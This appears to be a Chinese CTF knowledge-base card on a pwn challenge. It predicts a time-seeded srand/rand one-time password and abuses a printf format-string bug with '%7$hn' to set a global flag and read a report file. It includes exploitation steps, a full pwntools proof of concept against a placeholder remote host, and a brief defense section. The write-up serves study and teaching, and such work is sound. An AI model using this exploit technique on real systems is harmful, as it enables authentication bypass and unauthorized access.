---
id: ctf-pwn-srand-time-otp-predict-format-string-bss-flag-write
title: srand(time(0)+常量) OTP 预测 + printf 格式化字符串写 BSS flag：复算一次性口令后用 %hn 把标志改非 0 读 report
type: scenario
domain: ctf
path: ctf/pwn
technique: srand-time-otp-predict-format-string-bss-flag-write
tags:
- pwn
- ctf
- prng
- srand
- time-seed
- format-string
- bss-write
- hn
- no-pie
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1349
  verified_at: '2026-12-17T07:27:46+08:00'
  notes: 已对照原文与反编译代码核对：genOTPcode 的 srand(*a2+*a1+time(0)) 与 exp 中 ord(t)*2 种子复算、setStation 的 printf(buf)、flag 地址 0x804c058、%7$hn 按已打印 4 字符写 4、readLastReport 的 system(/bin/cat report.txt) 均一致；原文 exp payload 末尾多一个 n 不影响 %hn 写入；已删除 technique 中残留的题目名前缀并同步 staging 草稿；原文未给组件版本，未设 affected_versions。
url: /docs/ctf/pwn/ctf-pwn-srand-time-otp-predict-format-string-bss-flag-write/
draft: false
kb_aliases:
- srand time OTP 预测
- 一次性口令时间种子复算
- printf 格式化字符串写 bss flag
- '%7$hn 写 flag'
- 无 PIE 格式化字符串任意写
---

## 一句话结论

登录后程序用 `srand(*a2 + *a1 + time(0)); rand()` 生成一次性 OTP，种子只依赖秒级时间与用户名/密码两个常量首字符，本地用 ctypes 调同 libc 按当前时间复算即可通过；进入面板后 `setStation()` 的 `printf(buf)` 是格式化字符串漏洞且未开 PIE，用 `p32(flag_addr) + "%7$hn"` 把 BSS 上的 `flag` 改写成非 0，再触发 `readLastReport()` 执行 `system("/bin/cat report.txt")` 拿 flag。

## 原理

- **OTP 种子可预测**：`genOTPcode(a1,a2)` 取 `v2 = time(0); srand(*a2 + *a1 + v2); v3 = rand(); return v3 + (v3 >= 0xFFFFFFFF);`。`a1`/`a2` 是用户名与密码字符串（`valid_login`/`valid_password` 常量，首字符均为 `'t'`），因此种子 = `time(0) + 2*ord('t')`。在本地加载同版本 libc：`libc.srand(time(0)+ord('t')*2); libc.rand()`，同一秒内即可算出与目标一致的 OTP。原文 exp 用 `cdll.LoadLibrary` 调 `time/srand/rand` 复算。
- **为什么同一秒可行**：`time(0)` 秒级、种子只差一个常量偏移；本机/靶机时钟同步、本地或低延迟远程可对齐，必要时按 time±N 枚举。
- **格式化字符串**：`setStation()` 里 `buf[read(0, buf, 0x20u)] = 0; printf("Station: "); printf(buf);`——用户输入直接当格式串；checksec 为 Partial RELRO / Canary / NX / **No PIE**，BSS 上 `flag` 地址固定（原文二进制为 `0x804c058`）。
- **写 flag**：发送 `p32(flag_addr) + "%7$hn"`。格式串开头的 4 字节地址本身会被 printf 当普通字符输出（已打印 4 个字符），`%7$hn` 把“已打印字符数”4 写入第 7 个可变参数指向的地址——第 7 个参数位置正好落在这段 buf 起始处，于是 `flag` 低 16 位被写成 4（非 0）。
- **触发读取**：`readLastReport()` 判断 `if (flag) system("/bin/cat report.txt"); else printf("[-] Access denied!")`，flag 非 0 即执行命令输出 report 中的 flag。Canary 只在栈溢出路径起作用，格式化字符串任意写不受影响。

## 触发条件

- 登录后的 OTP 由 `srand(time(0)+常量)` + `rand()` 生成（常量可从用户名/密码常量串首字符得到）。
- 存在 `printf(用户输入)` 的格式化字符串漏洞，且目标地址（flag 等全局变量）在无 PIE 的固定地址。
- 目标地址出现在格式串所在栈缓冲区的可控参数位置（原文为第 7 个）。

## 利用步骤

1. 反编译确认 `valid_login`/`valid_password` 首字符与 `genOTPcode` 的种子公式；确认 `setStation` 的 `printf(buf)` 与 `flag` 的 BSS 地址。
2. 本地复算 OTP：
   ```python
   libc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
   libc.srand(libc.time(0) + ord("t") * 2)
   otp = libc.rand()
   ```
   登录（原文用户名 `test_account`、密码 `test_password`）并在 OTP 提示处发送 `str(otp)`。
3. 选 `Set station` 功能，发送 `p32(0x804c058) + b"%7$hn"`，把 `flag` 写成非 0。
4. 选 `Read report` 功能，触发 `system("cat report.txt")` 得到 flag。

## PoC

```python
from pwn import *
from ctypes import *
con = remote("target", 9999)

def otp():
    libc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
    libc.srand(libc.time(0) + ord("t") * 2)
    return libc.rand()

con.sendlineafter("Login: ", "test_account")
con.sendlineafter("Password: ", "test_password")
con.sendlineafter("code: ", str(otp()))

con.sendlineafter(">", "2")                       # Set station
con.sendlineafter(">", p32(0x804c058) + b"%7$hn")  # 4 字节地址先被打印 -> %hn 写 4 到 flag
con.sendlineafter(">", "1")                       # Read report -> system("cat report.txt")
```

## 变体与关联

- OTP 预测同类卡：[[ctf-pwn-srand-time-rand-sequence-prediction]]（`srand(time(0))` 99 轮猜数，种子无偏移）、[[ctf-pwn-seed-overwrite-rand-sequence-replay]]（溢出覆写种子为已知值）。
- 格式化字符串任意写同类卡：[[binary-pwn-format-string-got-hijack]]、[[binary-pwn-format-string-global-key-gate-two-hn-rwx-page-shellcode]]（同属写全局变量/门禁）。
- 变体：`%n` 系列写全局开关、`%hn` 写 GOT 低 16 位；无 PIE 时直接写固定 BSS/GOT 地址，有 PIE 时需先泄露基址。

## 检测与防御

- 用 `printf("%s", buf)` 或 `fputs(buf, stdout)` 输出用户数据；禁止用户可控格式串。
- OTP/验证码改用加密安全随机数（`/dev/urandom`、`getrandom`），不要用 `time(0)` 播种 `rand()`。
- 编译期开 PIE/Full RELRO 提高任意写门槛；安全判定标志不要放在可被格式化字符串直接改写的普通全局变量里。
